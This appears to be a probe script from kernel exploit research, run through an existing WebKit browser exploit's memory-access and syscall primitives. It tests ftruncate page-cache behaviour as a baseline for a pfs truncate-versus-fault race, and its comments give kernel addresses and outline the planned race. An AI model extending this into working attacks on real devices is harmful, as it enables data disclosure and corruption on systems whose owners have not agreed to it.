// probe561 — pfs ftruncate-shrink page-cache invalidation baseline (Stage A).
//
// research/subagent_vfs_vm_lifetime.md §7: pfs_getpages 0x80c39860 and
// pfs_putpages 0x80c39970 take only VM_OBJECT_WLOCK; vnode_pager_getpages
// 0x808b2f70 dispatches through vp->v_op with the vnode unlocked. pfs_setattr
// 0x80c312a0 frees the file's blocks (truncate_file 0x80b48020 at
// 0x80c320b1) BEFORE vnode_pager_setsize 0x808b3700 at 0x80c320fe, so a
// concurrent fault can see the old vnp_size and a freed block.
//
// This probe is the SAFE single-threaded baseline: map a 256 KiB scratch file,
// fault every page, mincore, ftruncate to one page, mincore again. Correct
// behavior = pages >=1 non-resident (or mincore ENOMEM). "Delayed" = any page
// >=1 still resident. Stage B (the actual fault-vs-truncate race) is separate
// and is FS-local data disclosure/corruption, NOT kernel R/W.
const P561_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  write: 0x4,
  ftruncate: 0x1e0,
  mmap: 0x1dd,
  munmap: 0x49,
  mincore: 0x4e,
};
const P561_PATH_ABS = '/user/system/webkit/webbrowser/p6_561';
const P561_PATH_REL = 'user/system/webkit/webbrowser/p6_561';
const P561_LEN = 0x40000;   // 256 KiB = 16 pages of 16 KiB
const P561_PAGE = 0x4000;
const P561_NP = P561_LEN / P561_PAGE;

let p561_abs = 0;
let p561_rel = 0;
let p561_page = 0;
let p561_vec1 = 0;
let p561_vec2 = 0;
let p561_fd = -1;
let p561_path = 0;
let p561_va = 0;

function p561_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p561_abs = malloc(0x80);
  p561_rel = malloc(0x80);
  p561_page = malloc(P561_PAGE);
  p561_vec1 = malloc(0x40);
  p561_vec2 = malloc(0x40);
  p561_str(p561_abs, P561_PATH_ABS);
  p561_str(p561_rel, P561_PATH_REL);
  for (let i = 0; i < P561_PAGE; i++) write8(p561_page + i, 0x41);
  for (let i = 0; i < 0x40; i++) { write8(p561_vec1 + i, 0xcc); write8(p561_vec2 + i, 0xcc); }
  globalThis.POC_ROUNDS = 4;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P561_SYS.open, [p561_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P561_SYS.open, [p561_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p561_fd < 0) return [ER];
    const calls = [S(P561_SYS.ftruncate, [p561_fd, P561_LEN], 'size')];
    for (let i = 0; i < P561_NP; i++) {
      calls.push(S(P561_SYS.write, [p561_fd, p561_page, P561_PAGE], 'w' + i));
    }
    calls.push(S(P561_SYS.mmap, [0, P561_LEN, 3, 1, p561_fd, 0], 'mmap'));
    calls.push(ER);
    return calls;
  }

  if (R === 2) {
    if (p561_fd < 0 || !p561_va) return [ER];
    return [
      S(P561_SYS.mincore, [p561_va, P561_LEN, p561_vec1], 'mincore_pre'),
      S(P561_SYS.ftruncate, [p561_fd, P561_PAGE], 'shrink'),
      S(P561_SYS.mincore, [p561_va, P561_LEN, p561_vec2], 'mincore_post'),
      ER,
    ];
  }

  if (R === 3) {
    if (p561_fd < 0) return [ER];
    return [
      S(P561_SYS.munmap, [p561_va, P561_LEN], 'munmap'),
      S(P561_SYS.close, [p561_fd], 'close'),
      S(P561_SYS.unlink, [p561_path], 'unlink'),
      ER,
    ];
  }
  return [ER];
}

function p561_num(x) {
  if (x === null || x === undefined) return -2;
  if (typeof x === 'number') return x;
  return Number(BigInt.asIntN(64, x));
}
function p561_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p561e'), 0);
  } catch (e) {
    return -1;
  }
}
function p561_vec(addr) {
  try {
    const b = read_memory(addr, P561_NP, 'p561v');
    let s = '';
    for (let i = 0; i < P561_NP; i++) s += (b[i] & 1) ? '1' : '0';
    return s;
  } catch (e) {
    return 'ERR';
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p561_num(v[1]);
    const r = p561_num(v[2]);
    if (a >= 0) { p561_fd = a; p561_path = p561_abs; }
    else if (r >= 0) { p561_fd = r; p561_path = p561_rel; }
    else { p561_fd = -1; p561_path = 0; }
    beacon('P561O', `abs=${a}|rel=${r}|use=${p561_fd}|errno=${p561_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    if (p561_fd < 0) { beacon('P561M', 'nofd'); return false; }
    // v[0]=getpid, v[1]=ftruncate, v[2..NP+1]=writes, v[NP+2]=mmap
    p561_va = p561_num(v[P561_NP + 2]);
    if (p561_va > 0) {
      let touched = 0;
      for (let i = 0; i < P561_NP; i++) {
        try { read_memory(p561_va + i * P561_PAGE, 1, 'touch'); touched++; } catch (e) { break; }
      }
      beacon('P561M', `va=0x${p561_va.toString(16)}|touched=${touched}/${P561_NP}`);
    } else {
      beacon('P561M', `va=${p561_va}|errno=${p561_errno(v[v.length - 1])}`);
    }
    return false;
  }
  if (R === 2) {
    beacon(
      'P561',
      `pre=${p561_vec(p561_vec1)}|mc1=${p561_num(v[1])}|shrink=${p561_num(v[2])}` +
        `|post=${p561_vec(p561_vec2)}|mc2=${p561_num(v[3])}|errno=${p561_errno(v[4])}`,
    );
    return false;
  }
  if (R === 3) {
    beacon('P561C', `munmap=${p561_num(v[1])}|close=${p561_num(v[2])}|unlink=${p561_num(v[3])}`);
    return false;
  }
  return false;
}

function poc_finish() {}
